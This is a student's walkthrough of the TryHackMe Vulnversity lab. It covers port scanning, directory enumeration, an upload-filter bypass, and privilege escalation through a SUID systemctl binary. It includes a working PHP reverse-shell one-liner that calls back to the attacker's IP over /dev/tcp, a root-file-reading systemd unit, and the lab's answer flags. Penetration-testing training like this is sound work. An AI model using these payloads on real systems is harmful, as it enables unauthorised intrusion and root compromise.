# TryHackMe Lab 5 – Vulnversity Walkthrough

* **Name:** Nur Auni Najiha Binti Mohd Zamri
* **Student ID:** 52215125840
* **Group:** L01-B04
* **Lecturer:** Ts. Adani Kamal

---

## Introduction
This report walks through my completion of the **Vulnversity** room on TryHackMe for Lab 5. The main goal of this lab was to get hands-on practice with a complete penetration testing workflow, starting from initial reconnaissance and enumeration all the way to exploiting a vulnerable web application and escalating privileges on a Linux target inside a safe, controlled lab environment.

## Objective
By the end of this lab, I aimed to:
* Scan the target machine to discover open ports and active services using **Nmap**
* Enumerate hidden directories on the web server using **Gobuster**
* Bypass file upload restrictions to gain remote code execution on the server
* Escalate privileges from a low-privileged web user to `root` and retrieve both flags

---

## Target
* **Platform:** TryHackMe (Vulnversity)
* **Target Machine IP:** `10.48.139.12`
* **Attacker Machine (AttackBox) IP:** `10.48.161.148` *(Note: Tasks 4 and 5 were completed in a follow-up lab session with Target IP `10.49.160.127` and AttackBox IP `10.49.135.197`)*

---

## Methodology
To keep my testing organized, I followed a standard four-stage penetration testing methodology:
1. **Reconnaissance:** Identifying open ports and service versions with Nmap.
2. **Enumeration:** Brute-forcing hidden web directories using Gobuster.
3. **Exploitation:** Testing upload filters, uploading a `.phtml` reverse shell, and catching an interactive session.
4. **Privilege Escalation:** Auditing SUID binaries and exploiting `/bin/systemctl` to gain root-level execution.

---

## Step-by-Step Walkthrough

### Step 1: Deploying the Machine
Started both the vulnerable lab machine and TryHackMe's browser-based AttackBox, waiting roughly 4–5 minutes to ensure all background services had finished booting before running any scans.

### Step 2: Reconnaissance with Nmap
Ran a service version scan using Nmap to identify open ports and running services:

```bash
nmap -sV 10.48.139.12
```

| Port | Service | Version |
| :--- | :--- | :--- |
| 21 | ftp | vsftpd 3.0.5 |
| 22 | ssh | OpenSSH 8.2p1 Ubuntu |
| 139 | netbios-ssn | Samba smbd 4.6.2 |
| 445 | netbios-ssn | Samba smbd 4.6.2 |
| 3128 | http-proxy | Squid http proxy 4.10 |
| 3333 | http | Apache httpd 2.4.41 (Ubuntu) |

The banners indicated an Ubuntu Linux host with an Apache web server running on port `3333` instead of the standard port `80`.

### Step 3: Directory Enumeration with Gobuster
Enumerated hidden directories on port `3333` using Gobuster and the DirBuster wordlist:

```bash
gobuster dir -u [http://10.48.139.12:3333](http://10.48.139.12:3333) -w /usr/share/wordlists/dirbuster/directory-list-1.0.txt
```

Discovered four directories:
* `/images` (Status: 301)
* `/css` (Status: 301)
* `/js` (Status: 301)
* `/internal` (Status: 301)

Visiting `http://10.48.139.12:3333/internal/` revealed a file upload form.

### Step 4: Compromising the Webserver
* Tested PHP file extensions and confirmed that standard `.php` files were blocked while `.phtml` bypassed the upload filter.
* Created a PHP reverse shell named `shell.phtml` on the AttackBox configured to connect back on port `1234`:
  ```php
  <?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.49.135.197/1234 0>&1'"); ?>
  ```
* Started a Netcat listener (`nc -lvnp 1234`), uploaded `shell.phtml` via `/internal/index.php`, and navigated to `http://10.49.160.127:3333/internal/uploads/shell.phtml` to catch an interactive shell as `www-data`.
* Checked `/home` (`ls -la /home`), identified user `bill`, and read `/home/bill/user.txt`.

### Step 5: Privilege Escalation
* Searched for root-owned SUID binaries across the filesystem:
  ```bash
  find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
  ```
* Identified `/bin/systemctl` with the SUID bit enabled.
* Created a temporary systemd service unit file in `/tmp` to copy `/root/root.txt` to `/tmp/flag.txt` with read permissions, then linked and started the service using `/bin/systemctl`:
  ```bash
  TF=$(mktemp).service
  echo '[Service]
  Type=oneshot
  ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/flag.txt && chmod 777 /tmp/flag.txt"
  [Install]
  WantedBy=multi-user.target' > $TF
  /bin/systemctl link $TF
  /bin/systemctl enable --now $TF
  cat /tmp/flag.txt
  ```

---

## Flags & Key Answers
* **Blocked Extension:** `.php`
* **Allowed Extension:** `.phtml`
* **Webserver User:** `bill`
* **User Flag:** `8bd7992fbe8a6ad22a63361004cfcedb`
* **Notable SUID Binary:** `/bin/systemctl`
* **Root Flag:** `a58ff8579f0a9270368d33a9966c7fd5`

---

## Screenshots / Evidence
* [ ] Task 1: Virtual environment setup and AttackBox deployment
* [ ] Task 2: Nmap service scan output showing port `3333` and Squid `4.10`
* [ ] Task 3: Gobuster directory scan output showing `/internal/`
* [ ] Task 4: File upload form (`shell.phtml`), Netcat reverse shell (`www-data`), and `/home/bill/user.txt`
* [ ] Task 5: SUID search output highlighting `/bin/systemctl` and `/tmp/flag.txt` root flag

---

## Conclusion
Completing the Vulnversity room gave me practical experience with how small misconfigurations can chain together into a full compromise. Scanning the target first showed that the web server was running on port `3333` instead of port `80`, and directory enumeration uncovered the `/internal/` upload page. Testing file extensions revealed that `.php` uploads were blocked while `.phtml` was allowed, letting me upload a reverse shell and gain a `www-data` session to read `/home/bill/user.txt`. Finally, checking SUID binaries pointed straight to `/bin/systemctl`, which allowed privilege escalation to `root` and access to `/root/root.txt`. In real systems, preventing this kind of chain comes down to enforcing strict allow-lists on file uploads, blocking script execution inside upload directories, and regularly reviewing SUID permissions.

---

## Reference
1. TryHackMe – Vulnversity Room: https://tryhackme.com/room/vulnversity
